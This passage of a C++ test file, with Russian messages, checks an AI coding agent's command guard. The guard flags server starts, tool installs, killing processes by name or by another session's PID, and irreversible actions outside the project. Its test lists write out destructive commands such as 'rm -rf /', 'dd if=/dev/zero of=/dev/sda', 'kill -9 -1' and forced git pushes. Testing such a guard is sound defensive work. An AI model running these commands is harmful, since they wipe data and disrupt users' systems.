    for (const char* c : {"python3 main.py", "python3 test_server.py -v", "node build.js", "PORT=1 python3 tools/check.py", "python3 server.py init-db",
                          "python3 -c \"import server\"", "pytest server.py", "python3 server.txt", "X=1 ls"})
        if (starts_server(c)) { std::printf("  ложный сервер: %s\n", c); CHECK(false); }
    for (const char* c : {"ls"})
        CHECK(!starts_server(c));
    for (const char* c : {"python3 -m http.server 8102 &", "python3 -m http.server 8102 > log.txt 2>&1 &",
                          "timeout 5 python3 -m http.server 8102", "python3 -m http.server --help", "npm test", "npm install",
                          "python3 server.py --check", "grep -r 'npm start' .", "python3 -m http.server 8000 | head",
                          "npm start && echo ok; ls", "echo uvicornish", "ls"})
        CHECK(!starts_server(c));
}

static void test_install_commands() {
    for (const char* c : {"pip install playwright", "pip3 install --break-system-packages -q playwright 2>&1 | tail -2",
                          "python3 -m pip install selenium", "sudo apt-get install -y libnss3", "apt install chromium", "apk add nodejs",
                          "cd /tmp && python3 -m playwright install chromium-headless-shell", "npx playwright install", "npm install -g serve",
                          "npm i -g http-server", "brew install node", "choco install nodejs", "winget install Python.Python.3",
                          "ls; PIP INSTALL requests", "pip install -q /tmp/playwright.whl && echo ok", "cargo install ripgrep"})
        if (!installs_tools(c)) { std::printf("  не распознана установка: %s\n", c); CHECK(false); }
    for (const char* c : {"pip install -r requirements.txt", "pip install -e .", "python -m pip install .", "pip install --requirement dev.txt",
                          "npm install", "npm ci", "npm install express", "pip list | grep playwright", "python3 test.py", "pip --version",
                          "cat install.md", "make install", "pip install -r req.txt; pytest -q", "pip install .[dev]"})
        if (installs_tools(c)) { std::printf("  ложное срабатывание: %s\n", c); CHECK(false); }
    Control ctl;
    CHECK(ctl.install_guard && ctl.subagent_steps == 16 && ctl.subagent_budget_s == 240);
    Json j;
    CHECK(Json::try_parse("{\"install_guard\":false,\"subagent_steps\":5,\"subagent_budget_s\":30}", j));
    ctl.apply(j, false);
    CHECK(!ctl.install_guard && ctl.subagent_steps == 5 && ctl.subagent_budget_s == 30);
}

static void test_dangerous_commands() {
    g_test = "dangerous";
    // Команда из происшествия 29.12.2026: цикл по tasklist с завершением каждого python.exe.
    const char* refused[] = {
        "for /f \"tokens=2 delims=,\" %a in ('tasklist /fi \"imagename eq python.exe\" /fo csv /nh') do taskkill /pid %~a /f",
        "taskkill /F /IM python.exe",
        "taskkill /im node.exe /f",
        "TASKKILL.EXE /F /IM chrome.exe",
        "taskkill /f /fi \"WINDOWTITLE eq server\"",
        "cd app && taskkill /IM python.exe /F & echo done",
        "pkill -f http.server",
        "pkill python",
        "bash -c \"pkill -f server\"",
        "sh -c 'killall node'",
        "killall node",
        "sudo killall -9 python3",
        "kill -9 $(pgrep python)",
        "kill $(pidof node)",
        "pgrep -f server | xargs kill",
        "ps aux | grep python | awk '{print $2}' | xargs kill -9",
        "kill -9 -1",
        "Stop-Process -Name python -Force",
        "powershell -Command \"Stop-Process -Name node\"",
        "Get-Process python | Stop-Process -Force",
        "powershell \"Get-Process node | ForEach-Object { $_.Kill() }\"",
        "wmic process where \"name='python.exe'\" delete",
        "wmic process where name='node.exe' call terminate",
        "Get-CimInstance Win32_Process -Filter \"name='python.exe'\" | Remove-CimInstance",
        "shutdown /s /t 0",
        "shutdown.exe -r",
        "echo ok && shutdown -h now",
        "sudo reboot",
        "Restart-Computer -Force",
        "Stop-Computer",
        "poweroff",
        "C:\\Windows\\System32\\shutdown.exe /r",
    };
    for (auto c : refused) {
        ++g_checks;
        if (dangerous_command(c).empty()) {
            ++g_failed;
            std::printf("  FAIL  [dangerous] не отклонена: %s\n", c);
        }
    }
    const char* allowed[] = {
        "taskkill /PID 12345 /F",
        "taskkill /pid 4321 /t /f",
        "kill 12345",
        "kill -9 4242",
        "kill -TERM 77",
        "Stop-Process -Id 5120 -Force",
        "python -m http.server 8101",
        "netstat -ano | findstr :8101",
        "tasklist /fi \"imagename eq python.exe\"",
        "pgrep -f http.server",
        "ps aux",
        "npm test",
        "node --check app.js",
        "git log --oneline -5",
        "echo shutdown complete",
        "echo \"reboot\" > note.txt",

        "grep -rn \"reboot\" src",
        "python manage.py shutdown_hook",
        "cat killall.md",
        "echo taskkill",
        "wmic process where processid=4242 delete",
    };
    for (auto c : allowed) {
        ++g_checks;
        if (!dangerous_command(c).empty()) {
            ++g_failed;
            std::printf("  FAIL  [dangerous] отклонена зря: %s\n", c);
        }
    }
    CHECK(dangerous_command("pkill node").find("background_command") != std::string::npos);

    // Завершение по номеру: только свои процессы. Свои здесь — 4242 и 777.
    const std::function<bool(long long)> own = [](long long pid) { return pid == 4242 || pid == 777; };
    const char* foreign[] = {
        "taskkill /PID 12345 /F",
        "taskkill /pid 4242 /pid 999 /f",
        "taskkill /f /pid %p%",
        "taskkill /F /PID:5120",
        "kill 12345",
        "kill -9 999",
        "kill -TERM 77",
        "kill -s KILL 55",
        "kill -- -1234",
        "kill $PID",
        "kill 0",
        "kill -9 1",
        "kill 4242 999",
        "sudo kill 999",
        "cd app && kill 999",
        "bash -c \"kill 999\"",
        "/bin/kill 999",
        "Stop-Process -Id 5120 -Force",
        "Stop-Process -Id 4242,5120",
        "Stop-Process -Id $p",
        "Stop-Process 5120",
        "powershell -Command \"Stop-Process 5120 -Force\"",
        "kill -Id 5120",
        "wmic process where processid=999 delete",
        "powershell \"[System.Diagnostics.Process]::GetProcessById(999).Kill()\"",
        "python -c \"import os; os.kill(999, 9)\"",
        "node -e \"process.kill(999)\"",
    };
    for (auto c : foreign) {
        ++g_checks;
        if (dangerous_command(c, &own).empty()) {
            ++g_failed;
            std::printf("  FAIL  [dangerous] чужой номер не отклонён: %s\n", c);
        }
    }
    const char* own_ok[] = {
        "taskkill /PID 4242 /F",
        "taskkill /pid 4242 /t /f",
        "taskkill /pid 4242 /pid 777 /f",
        "kill 4242",
        "kill -9 777",
        "kill -TERM 4242 777",
        "kill $!",
        "python3 server.py & sleep 2; curl -s localhost:8000; kill $!",
        "node s.js & PID=$!; sleep 1; kill $PID",
        "kill %1",
        "kill -0 12345",
        "kill -l",
        "Stop-Process -Id 4242 -Force",
        "Stop-Process 4242",
        "$p = Start-Process python -ArgumentList server.py -PassThru; Start-Sleep 2; Stop-Process -Id $p.Id",
        "wmic process where processid=4242 delete",
        "python -c \"import os; os.kill(4242, 15)\"",
        "echo kill 999",
        "git commit -m \"kill 999 bug\"",
        "npm run kill",
        "grep -rn kill src",
        "python manage.py runserver 8000",
    };
    for (auto c : own_ok) {
        ++g_checks;
        if (!dangerous_command(c, &own).empty()) {
            ++g_failed;
            std::printf("  FAIL  [dangerous] своё отклонено зря: %s\n", c);
        }
    }
    CHECK(dangerous_command("kill 999", &own).find("не этой сессией") != std::string::npos);
    CHECK(!dangerous_command("pkill node", &own).empty());   // запрет по имени остаётся и с проверкой номеров

    // Чей процесс: потомок этой программы — свой; сама программа, её родитель, системные и несуществующие — нет.
    {
        BackgroundProc child;
        std::string err;
#ifdef _WIN32
        bool started = child.start("ping -n 20 127.0.0.1 >nul", fs::current_path(), "", err);
        long long self = static_cast<long long>(_getpid());
#else
        bool started = child.start("sleep 20", fs::current_path(), "", err);
        long long self = static_cast<long long>(getpid());
        CHECK(!pid_is_own_descendant(static_cast<long long>(getppid())));
#endif
        CHECK(started);
        CHECK(child.pid() > 1);
        CHECK(pid_is_own_descendant(child.pid()));
        CHECK(!pid_is_own_descendant(self));
        CHECK(!pid_is_own_descendant(0));
        CHECK(!pid_is_own_descendant(1));
        CHECK(!pid_is_own_descendant(4));
        CHECK(!pid_is_own_descendant(-5));
        CHECK(!pid_is_own_descendant(2147480000LL));
        child.stop();
    }

    // Необратимое за пределами проекта: вопрос в любом режиме.
#ifdef _WIN32
    const fs::path proj = "C:\\work\\proj";
    const char* in_proj = "rd /s /q C:\\work\\proj\\build";
#else
    const fs::path proj = "/home/u/proj";
    const char* in_proj = "rm -rf /home/u/proj/dist";
#endif
    const char* risky[] = {
        "rm -rf /",
        "rm -rf ~",
        "rm -rf ~/work",
        "rm -rf ../other",
        "rm -rf /home/u/other",
        "rm -rf $HOME/x",
        "sudo rm -rf /var/lib/x",
        "rm -fr /home/u/proj/../x",
        "rm -rf /home/u",
        "cd build && rm -rf ../../other",
        "rd /s /q C:\\Users\\u\\Documents",  // privacy-check: allow
        "del /s /q C:\\data\\*",
        "Remove-Item -Recurse -Force C:\\Users\\u\\AppData",  // privacy-check: allow
        "Remove-Item -Recurse -Force $env:USERPROFILE\\Documents",
        "git push --force origin main",
        "git push -f",
        "git push origin +main",
        "git push origin --delete feature",
        "git push origin :feature",
        "format D: /q",
        "mkfs.ext4 /dev/sdb1",
        "dd if=/dev/zero of=/dev/sda",
        "reg delete HKCU\\Software\\X /f",
        "sc stop Spooler",
        "net stop wuauserv",
        "chmod -R 777 /",
        "Set-ExecutionPolicy Unrestricted",
    };
    for (auto c : risky) {
        ++g_checks;
        if (risky_command(c, proj).empty()) {
            ++g_failed;
            std::printf("  FAIL  [risky] вопрос не задан: %s\n", c);
        }
    }
    const char* calm[] = {
        "rm -rf build",
        "rm -rf ./node_modules",
        "rm -rf /tmp/x",
        "rm -rf $TMPDIR/x",
        "rm file.txt",
        "rm -f a.txt",
        "rd /s /q build",
        "del /q out\\*.obj",
        "Remove-Item -Recurse -Force dist",
        "git push",
        "git push origin main",
        "git push -u origin feature",
        "git push origin HEAD:main",
        "git status",
        "echo format",
        "python format.py",
        "npm run format",
        "dd if=a.bin of=b.bin",
        "chmod -R 755 scripts",
        "chmod +x run.sh",
        "grep -r \"rm -rf /\" docs",
        "echo \"rm -rf /\"",
        "python -m http.server 8101",
        in_proj,
    };
    for (auto c : calm) {
        ++g_checks;
        if (!risky_command(c, proj).empty()) {
            ++g_failed;
            std::printf("  FAIL  [risky] вопрос задан зря: %s (%s)\n", c, risky_command(c, proj).c_str());
        }
    }

    // Настройки контроля: читаются из конфига, команды проверки — только из доверенного.
    Control c;
    c.apply(Json::parse("{\"plan_tool\":false,\"max_bounces\":5,\"verifier\":true,\"checks\":[\"npm test\"]}"), false);
    CHECK(!c.plan_tool && c.max_bounces == 5 && c.verifier && c.checks.empty());
    c.apply(Json::parse("{\"checks\":[\"npm test\"]}"), true);
    CHECK_EQ(c.checks.size(), size_t(1));
    CHECK(c.length_recovery && c.gate_plan && c.gate_checks && c.gate_verify && c.subagents && c.loop_guard);
}

int main() {
    struct T { const char* name; void (*fn)(); };
    const T tests[] = {{"json", test_json},         {"util", test_util},           {"textproto", test_text_protocol},
                       {"sse", test_sse_and_chunked}, {"glob", test_glob},         {"permissions", test_permissions},
                       {"diff", test_diff},         {"snapshots", test_snapshots}, {"paths", test_paths_and_args},
                       {"keys", test_keys},         {"render", test_render},
                       {"dangerous", test_dangerous_commands},
                       {"install", test_install_commands}, {"server", test_server_commands}};
    for (auto& t : tests) {
        int before = g_failed;
        t.fn();
        std::printf("  %s  %s\n", g_failed == before ? "ok  " : "FAIL", t.name);
    }
    std::printf("%d проверок, не прошло: %d\n", g_checks, g_failed);
    return g_failed ? 1 : 0;
}
